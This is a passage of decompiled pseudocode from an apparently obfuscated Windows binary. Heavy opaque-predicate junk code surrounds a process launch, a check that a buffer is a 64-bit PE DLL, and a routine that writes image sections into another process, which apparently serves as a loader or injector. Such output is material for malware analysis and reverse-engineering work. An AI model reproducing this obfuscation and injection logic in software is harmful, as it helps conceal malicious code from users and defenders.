                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_474 = 0;
              }
              local_2b0 = 0x68;
              local_2c0 = &local_290;
              local_2e8 = 0;
              while( true ) {
                local_470 = (((uVar1 ^ (uint)&local_649) + 0x2c4c1656 ^ 0x724e48f9) * 0x12f57800 >>
                             0x15 & 1) == 0;
                if (!(bool)local_470) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_46c = 0;
                }
                local_468 = (((uVar1 ^ (uint)&local_649) + 0x79364235 ^ 0x59b96840) * 0x208f2a75 >>
                             0x1e & 1) == 0;
                if (!(bool)local_468) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_464 = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x727b555e;
                uVar7 = uVar2 + 0x817ba6a5;
                local_460 = (uVar7 + (uVar2 ^ uVar7) * -0x7e84595b >> 0x1a & 1) == 0;
                if (!(bool)local_460) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_45c = 0;
                }
                if (0x67 < local_2e8) break;
                local_458 = (((uVar1 ^ (uint)&local_649) + 0x6a475a89 ^ 0xd32ab502) * -0x46921075 >>
                             0x1d & 1) == 0;
                if (!(bool)local_458) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_454 = 0;
                }
                local_450 = (((uVar1 ^ (uint)&local_649) + 0xa9857430 ^ 0x4b23a26c) * -0x1d5929a3 >>
                             0x1a & 1) == 0;
                if (!(bool)local_450) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_44c = 0;
                }
                local_448 = (((uVar1 ^ (uint)&local_649) + 0x8fd429d5 ^ 0x2bb472d7) * -0x5b9fa4fd >>
                             0x17 & 1) == 0;
                if (!(bool)local_448) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_444 = 0;
                }
                local_440 = (((uVar1 ^ (uint)&local_649) + 0x77a3eabb ^ 0x7fd66e6) * -0xb9d1800 >>
                             0x19 & 1) == 0;
                if (!(bool)local_440) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_43c = 0;
                }
                *(undefined1 *)((longlong)&local_2c0->cb + local_2e8) = 0;
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0xea1c7a57;
                uVar7 = uVar2 + 0x21ec73be;
                local_438 = (uVar7 + (uVar2 ^ uVar7) * 0x21ec73bf >> 0x1a & 1) == 0;
                if (!(bool)local_438) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_434 = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x556938d1;
                local_430 = ((uVar2 * 0x41286580 ^ uVar2 * 0x4a8250cb >> 0xd) >> 9 & 1) == 0;
                if (!(bool)local_430) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_42c = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x695d9bc7;
                local_428 = ((uVar2 * -0x2f339f80 ^ uVar2 * 0x4da198c1 >> 0xd) >> 7 & 1) == 0;
                if (!(bool)local_428) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_424 = 0;
                }
                local_2e8 = local_2e8 + 1;
                local_420 = (((uVar1 ^ (uint)&local_649) + 0x3277cdfc ^ 0xf2c7aa6a) * -0x7cc34800 >>
                             0x1d & 1) == 0;
                if (!(bool)local_420) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_41c = 0;
                }
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x8820fd36;
              local_418 = ((uVar2 * -0x37fa9980 ^ uVar2 * -0x306ff533 >> 0xd) >> 0xf & 1) == 0;
              if (!(bool)local_418) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_414 = 0;
              }
              local_2c8 = 0x18;
              local_2d8 = &local_2a8;
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x2e31fe87;
              local_410 = ((uVar2 * 0x30a57a80 ^ uVar2 * 0x4a614af5 >> 0xd) >> 0xb & 1) == 0;
              if (!(bool)local_410) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_40c = 0;
              }
              local_408 = ((uVar1 ^ (uint)&local_649 ^ 0xd8959e52) * -0x624a8e9d >> 0x11 & 1) == 0;
              if (!(bool)local_408) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_404 = 0;
              }
              local_2f0 = 0;
              while( true ) {
                local_400 = (((uVar1 ^ (uint)&local_649) + 0x1be0927b ^ 0x7b1743ce) * -0x41725800 >>
                             0xe & 1) == 0;
                if (!(bool)local_400) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3fc = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x67677745;
                uVar7 = uVar2 + 0xac817b46;
                local_3f8 = (uVar7 + (uVar2 ^ uVar7) * -0x537e84b9 >> 4 & 1) == 0;
                if (!(bool)local_3f8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3f4 = 0;
                }
                local_3f0 = ((uVar1 ^ (uint)&local_649 ^ 0x24718d79) * -0x425b4d80 >> 0x19 & 1) == 0
                ;
                if (!(bool)local_3f0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3ec = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x7c136afb;
                uVar7 = uVar2 + 0xcd4f7477;
                local_3e8 = (uVar7 + (uVar2 ^ uVar7) * -0x32b08b89 >> 0x19 & 1) == 0;
                if (!(bool)local_3e8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3e4 = 0;
                }
                if (0x17 < local_2f0) break;
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x50c5425a;
                uVar7 = uVar2 + 0x59b126f1;
                local_3e0 = (uVar7 + (uVar2 ^ uVar7) * 0x59b126f1 >> 0x10 & 1) == 0;
                if (!(bool)local_3e0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3dc = 0;
                }
                *(undefined1 *)((longlong)&local_2d8->hProcess + local_2f0) = 0;
                uVar6 = local_2f0 & 1 | local_2f0 ^ 1;
                local_2f0 = (local_2f0 ^ 0xfffffffffffffffe) & local_2f0;
                uVar8 = (uVar6 ^ 0xffffffffffffffff) & local_2f0 |
                        uVar6 & (local_2f0 ^ 0xffffffffffffffff);
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0xfddfd5e5;
                uVar7 = uVar2 + 0x9ce5b9bc;
                local_3d8 = (uVar7 + (uVar2 ^ uVar7) * -0x631a4643 >> 4 & 1) == 0;
                if (!(bool)local_3d8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3d4 = 0;
                }
                local_3d0 = ((uVar1 ^ (uint)&local_649 ^ 0xf7c73c4c) * -0x24222680 >> 0x16 & 1) == 0
                ;
                if (!(bool)local_3d0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3cc = 0;
                }
                uVar6 = (((uVar6 ^ 0xffffffffffffffff | local_2f0 ^ 0xffffffffffffffff) ^
                         0xffffffffffffffff) &
                        ((ulonglong)&local_649 & 0xffffffff ^ 0xfb7f1669b40844c5 |
                        (ulonglong)&local_649 & 0xffffffff ^ 0x480e9964bf7bb3a)) << 1;
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x1cce0435;
                uVar7 = uVar2 + 0x6b6a4bb1;
                local_3c8 = (uVar7 + (uVar2 ^ uVar7) * 0x6b6a4bb1 >> 5 & 1) == 0;
                if (!(bool)local_3c8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3c4 = 0;
                }
                uVar2 = (uint)&local_649 ^ 0xb553854c;
                uVar7 = (uint)&local_649 ^ 0x4aac7ab3;
                uVar9 = (ulonglong)
                        (((local_640 + 0xda07084dU ^ 0xffffffff) & uVar2 |
                         local_640 + 0xda07084dU & uVar7) ^
                        ((local_640 + 0xda07084dU ^ 0xffffffff) & uVar2 |
                        local_640 + 0xda07084dU & uVar7));
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x16168e4d;
                local_3c0 = ((uVar2 * -0x7c0180 ^ uVar2 * 0x45ff07fd >> 0xd) >> 0xe & 1) == 0;
                if (!(bool)local_3c0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3bc = 0;
                }
                uVar19 = (ulonglong)&local_649 & 0xffffffff ^ 0x4ca74ca079efe6b;
                uVar26 = uVar9 << 7 ^ 0xffffffffffffffff;
                uVar13 = (ulonglong)&local_649 & 0xffffffff ^ 0xfb358b35f8610194;
                uVar10 = (ulonglong)
                         ((local_640 + 0x9c05585fU ^ 0xffffffff) & local_640 + 0x9c05585fU |
                         local_640 + 0x9c05585fU & (local_640 + 0x9c05585fU ^ 0xffffffff));
                uVar15 = uVar10 + 0xeb38724c;
                uVar11 = (ulonglong)
                         ((local_640 + 0xb532d30bU ^ 0xffffffff) & local_640 + 0xb532d30bU |
                         local_640 + 0xb532d30bU & (local_640 + 0xb532d30bU ^ 0xffffffff));
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0xf73ef44b;
                local_3b8 = ((uVar2 * -0x6ff80f80 ^ uVar2 * 0x37200fe1 >> 0xd) >> 8 & 1) == 0;
                if (!(bool)local_3b8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3b4 = 0;
                }
                local_3b0 = (((uVar1 ^ (uint)&local_649) + 0x27e51d17 ^ 0x25bedcb1) * 0x25bc1a7 >>
                             0x16 & 1) == 0;
                if (!(bool)local_3b0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3ac = 0;
                }
                uVar7 = (uint)&local_649 ^ 0xa397b8a1;
                uVar2 = (uint)&local_649 ^ 0x5c68475e;
                uVar12 = (ulonglong)
                         (((local_640 + 0xda3ee4bU ^ 0xffffffff) & uVar7 |
                          local_640 + 0xda3ee4bU & uVar2) ^
                         ((-(-0xda3ee4b - local_640) ^ 0xffffffffU) & uVar7 |
                         -(-0xda3ee4b - local_640) & uVar2));
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x69d92494;
                uVar7 = uVar2 + 0x69a5eb6c;
                local_3a8 = (uVar7 + (uVar2 ^ uVar7) * 0x69a5eb6d >> 0x1b & 1) == 0;
                if (!(bool)local_3a8) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_3a4 = 0;
                }
                local_3a0 = (((uVar1 ^ (uint)&local_649) + 0x29994f06 ^ 0xc17ae25) * 0x77091800 >>
                             0x15 & 1) == 0;
                if (!(bool)local_3a0) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_39c = 0;
                }
                uVar16 = (ulonglong)&local_649 & 0xffffffff ^ 0xe1045194b74d5643;
                uVar16 = uVar16 ^ (uVar16 & 0xffffffff78c3ce77 |
                                  ((ulonglong)&local_649 & 0xffffffff ^ 0x1efbae6b48b2a9bc) &
                                  0x873c3188);
                uVar20 = (ulonglong)&local_649 & 0xffffffff ^ 0xf6374567f18cae5a;
                uVar20 = uVar20 ^ (uVar20 & 0xffffffff38aebc27 |
                                  ((ulonglong)&local_649 & 0xffffffff ^ 0x9c8ba980e7351a5) &
                                  0xc75143d8);
                uVar21 = (ulonglong)&local_649 & 0xffffffff ^ 0x258ff162096a2054;
                uVar24 = (ulonglong)&local_649 & 0xffffffff ^ 0xda700e9df695dfab;
                uVar6 = (uVar8 & uVar6 | uVar8 ^ uVar6) +
                        ((uVar8 ^ uVar6 ^ 0xffffffffffffffff) & uVar8) +
                        (((uVar9 ^ 0xffffffffffffffff) & uVar19 | uVar9 & uVar13) ^
                         (uVar26 & uVar19 | uVar9 << 7 & uVar13) |
                        ((uVar9 ^ 0xffffffffffffffff | uVar26) ^ 0xffffffffffffffff) &
                        (uVar19 | uVar13)) +
                        (((((-(uVar15 & uVar10 | uVar15 ^ uVar10) - (-uVar10 - uVar15)) -
                           (((uVar11 ^ 0xffffffffffffffff |
                             (uVar11 & 0xd9572346 | uVar11 ^ 0xd9572346) ^ 0xffffffffffffffff) ^
                            0xffffffffffffffff) &
                           ((ulonglong)&local_649 & 0xffffffff ^ 0x1e288a7bc344cab5 |
                           (ulonglong)&local_649 & 0xffffffff ^ 0xe1d775843cbb354a))) -
                          (((uVar12 ^ 0xffffffffffffffff) & 0xce14cc51 ^ 0xffffffffffffffff) &
                           0xce14cc51 | uVar12 & 0xffffffff31eb33ae)) -
                         ((uVar16 ^ 0xffffffffffffffff) & 0x873c3188 | uVar16 & 0xffffffff78c3ce77))
                        - (((uVar20 ^ 0xffffffffffffffff) & uVar21 | uVar20 & uVar24) ^
                          (uVar21 & 0xffffffff38aebc27 | uVar24 & 0xc75143d8)));
                uVar8 = (ulonglong)
                        ((-(-0x448d738b - local_640) ^ 0xffffffffU) & local_640 + 0x448d738bU |
                        -(-0x448d738b - local_640) & (local_640 + 0x448d738bU ^ 0xffffffff));
                local_2f0 = (uVar6 ^ 0xffffffffffffffff) & uVar8 |
                            uVar6 & (uVar8 ^ 0xffffffffffffffff);
              }
              local_398 = (((uVar1 ^ (uint)&local_649) + 0x5e2f5041 ^ 0x4dbb80e5) * 0x1394d0a5 >>
                           0x18 & 1) == 0;
              if (!(bool)local_398) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_394 = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x458c35a3;
              uVar7 = uVar2 + 0x3ebf6819;
              local_390 = (uVar7 + (uVar2 ^ uVar7) * 0x3ebf6819 >> 0xd & 1) == 0;
              if (!(bool)local_390) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_38c = 0;
              }
              local_388 = (((uVar1 ^ (uint)&local_649) + 0x25ac4a4b ^ 0xce1cb9b6) * -0x78601800 >>
                           0x1b & 1) == 0;
              if (!(bool)local_388) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_384 = 0;
              }
              local_380 = (((uVar1 ^ (uint)&local_649) + 0x8aa90b9a ^ 0xfa56082c) * -0x7e24800 >>
                           0x1d & 1) == 0;
              if (!(bool)local_380) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_37c = 0;
              }
              local_290.cb = 0x68;
              local_378 = (((uVar1 ^ (uint)&local_649) + 0x48ae952d ^ 0xe08ab0d1) * 0x212fe800 >>
                           0x10 & 1) == 0;
              if (!(bool)local_378) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_374 = 0;
              }
              local_370 = (((uVar1 ^ (uint)&local_649) + 0x1ef59299 ^ 0xec13b205) * -0xd19df63 >>
                           0x1e & 1) == 0;
              if (!(bool)local_370) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_36c = 0;
              }
              local_368 = (((uVar1 ^ (uint)&local_649) + 0xe876f0b ^ 0xd23cca0e) * -0x23445afb >>
                           0x1d & 1) == 0;
              if (!(bool)local_368) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_364 = 0;
              }
              local_2d0 = local_2d8;
              local_2b8 = local_2c0;
              local_2dc = CreateProcessW(local_300,(LPWSTR)0x0,(LPSECURITY_ATTRIBUTES)0x0,
                                         (LPSECURITY_ATTRIBUTES)0x0,0,0,(LPVOID)0x0,(LPCWSTR)0x0,
                                         &local_290,&local_2a8);
              local_360 = (((uVar1 ^ (uint)&local_649) + 0xd4b2af42 ^ 0x30b78291) * 0x296e9800 >>
                           0x18 & 1) == 0;
              if (!(bool)local_360) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_35c = 0;
              }
              uVar2 = uVar1 ^ (uint)&local_649 ^ 0x900e5ad1;
              uVar7 = uVar2 + 0x4a62b2a0;
              local_358 = (uVar7 + (uVar2 ^ uVar7) * 0x4a62b2a1 >> 0x12 & 1) == 0;
              if (!(bool)local_358) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_354 = 0;
              }
              local_350 = ((uVar1 ^ (uint)&local_649 ^ 0xc70ca137) * -0x781eb880 >> 0x1a & 1) == 0;
              if (!(bool)local_350) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
                local_34c = 0;
              }
              if (local_2dc != 0) {
                local_348 = (((uVar1 ^ (uint)&local_649) + 0x4ac1fb2c ^ 0x23256d8d) * 0x24b50800 >>
                             0x16 & 1) == 0;
                if (!(bool)local_348) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_344 = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x5e210d07;
                uVar7 = uVar2 + 0x1ffbd99e;
                local_340 = (uVar7 + (uVar2 ^ uVar7) * 0x1ffbd99f >> 1 & 1) == 0;
                if (!(bool)local_340) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_33c = 0;
                }
                local_338 = (((uVar1 ^ (uint)&local_649) + 0x82bcc960 ^ 0x71133cd9) * 0x7fadc800 >>
                             0x11 & 1) == 0;
                if (!(bool)local_338) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_334 = 0;
                }
                CloseHandle(local_2a8.hProcess);
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x5a15693e;
                uVar7 = uVar2 + 0x2eb02ad7;
                local_330 = (uVar7 + (uVar2 ^ uVar7) * 0x2eb02ad7 >> 0x1b & 1) == 0;
                if (!(bool)local_330) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_32c = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0x5aacec20;
                uVar7 = uVar2 + 0x20da5231;
                local_328 = (uVar7 + (uVar2 ^ uVar7) * 0x20da5231 >> 0xc & 1) == 0;
                if (!(bool)local_328) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_324 = 0;
                }
                uVar2 = uVar1 ^ (uint)&local_649 ^ 0xa41be0f;
                uVar7 = uVar2 + 0x5821d888;
                local_320 = (uVar7 + (uVar2 ^ uVar7) * 0x5821d889 >> 0x11 & 1) == 0;
                if (!(bool)local_320) {
                  uVar2 = 0;
                  do {
                    uVar2 = uVar2 + 1;
                  } while (uVar2 < ((uint)&local_649 & 3) + 1);
                  local_31c = 0;
                }
                CloseHandle(local_2a8.hThread);
                uVar1 = uVar1 ^ (uint)&local_649 ^ 0x8bb5e123;
                uVar2 = uVar1 + 0x409c982e;
                local_318 = (uVar2 + (uVar1 ^ uVar2) * 0x409c982f >> 0x1a & 1) == 0;
                if (!(bool)local_318) {
                  uVar1 = 0;
                  do {
                    uVar1 = uVar1 + 1;
                  } while (uVar1 < ((uint)&local_649 & 3) + 1);
                  local_314 = 0;
                }
                    /* WARNING: Subroutine does not return */
                ExitProcess(0);
              }
              if ((((uVar1 ^ (uint)&local_649) + 0xcb112c83 ^ 0x6e815966) * -0x7c50d800 >> 0x17 & 1)
                  != 0) {
                uVar2 = 0;
                do {
                  uVar2 = uVar2 + 1;
                } while (uVar2 < ((uint)&local_649 & 3) + 1);
              }
              local_639 = 1;
            }
          }
          goto LAB_1400a1b4c;
        }
      }
      uVar2 = uVar1 ^ (uint)&local_649 ^ 0x4b772446;
      uVar7 = uVar2 + 0x45a5d07b;
      if ((uVar7 + (uVar2 ^ uVar7) * 0x45a5d07b >> 1 & 1) != 0) {
        uVar2 = 0;
        do {
          uVar2 = uVar2 + 1;
        } while (uVar2 < ((uint)&local_649 & 3) + 1);
      }
      local_639 = 0;
      goto LAB_1400a1b4c;
    }
  }
  local_639 = 0;
LAB_1400a1b4c:
  uVar1 = uVar1 ^ (uint)&local_649 ^ 0x79af2473;
  uVar2 = uVar1 + 0x98a3644a;
  iVar5 = (uVar1 ^ uVar2) * -0x675c9bb5;
  bVar27 = (uVar2 + iVar5 >> 0xc & 1) == 0;
  uVar1 = CONCAT31((int3)((uint)iVar5 >> 8),bVar27);
  if (!bVar27) {
    uVar1 = 0;
    do {
      uVar1 = uVar1 + 1;
    } while (uVar1 < ((uint)&local_649 & 3) + 1);
    uVar1 = (local_644 ^ 0x7137605a) * -0x537637e3 >> 0xd;
  }
  return CONCAT31((int3)(uVar1 >> 8),local_639);
}

/* ---- FUN_1400a1c20 @ 0x1400a1c20 ---- */
undefined4 FUN_1400a1c20(short *param_1,ulonglong param_2)

{
  int *piVar1;
  undefined4 local_24;
  
  if (param_2 < 0x40) {
    local_24 = 0;
  }
  else if (*param_1 == 0x5a4d) {
    if ((*(int *)(param_1 + 0x1e) < 1) ||
       (param_2 - 0x108 < (ulonglong)(longlong)*(int *)(param_1 + 0x1e))) {
      local_24 = 0;
    }
    else {
      piVar1 = (int *)((longlong)param_1 + (longlong)*(int *)(param_1 + 0x1e));
      if (*piVar1 == 0x4550) {
        if ((short)piVar1[1] == -0x799c) {
          if ((*(ushort *)((longlong)piVar1 + 0x16) & 0x2000) == 0) {
            local_24 = 0;
          }
          else {
            local_24 = 1;
          }
        }
        else {
          local_24 = 0;
        }
      }
      else {
        local_24 = 0;
      }
    }
  }
  else {
    local_24 = 0;
  }
  return local_24;
}

/* ---- FUN_1400a1d10 @ 0x1400a1d10 ---- */
undefined1 FUN_1400a1d10(undefined8 param_1,longlong param_2,longlong param_3,longlong param_4)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  longlong lVar4;
  HANDLE pvVar5;
  LPVOID lpMem;
  undefined1 local_52;
  undefined1 local_20 [8];
  longlong local_18;
  longlong local_10;
  
  uVar1 = *(uint *)(param_4 + 0x10);
  uVar2 = *(uint *)(param_4 + 8);
  if (uVar2 == 0) {
    local_52 = 1;
  }
  else {
    lVar4 = param_2 + (ulonglong)*(uint *)(param_4 + 0xc);
    local_18 = param_2;
    local_10 = param_3;
    if ((uVar1 == 0) ||
       (iVar3 = (*DAT_1400ab1f0)(param_1,lVar4,param_3 + (ulonglong)*(uint *)(param_4 + 0x14),uVar1,
                                 local_20), -1 < iVar3)) {
      if (uVar1 < uVar2) {
        pvVar5 = GetProcessHeap();
        lpMem = HeapAlloc(pvVar5,8,(ulonglong)(uVar2 - uVar1));
        if (lpMem == (LPVOID)0x0) {
          return 0;
        }
        iVar3 = (*DAT_1400ab1f0)(param_1,lVar4 + (ulonglong)uVar1,lpMem,(ulonglong)(uVar2 - uVar1),
                                 local_20);
        pvVar5 = GetProcessHeap();
        HeapFree(pvVar5,0,lpMem);
        if (iVar3 < 0) {
          return 0;
        }
      }
      local_52 = 1;
    }
    else {
      local_52 = 0;
    }
  }
  return local_52;
}

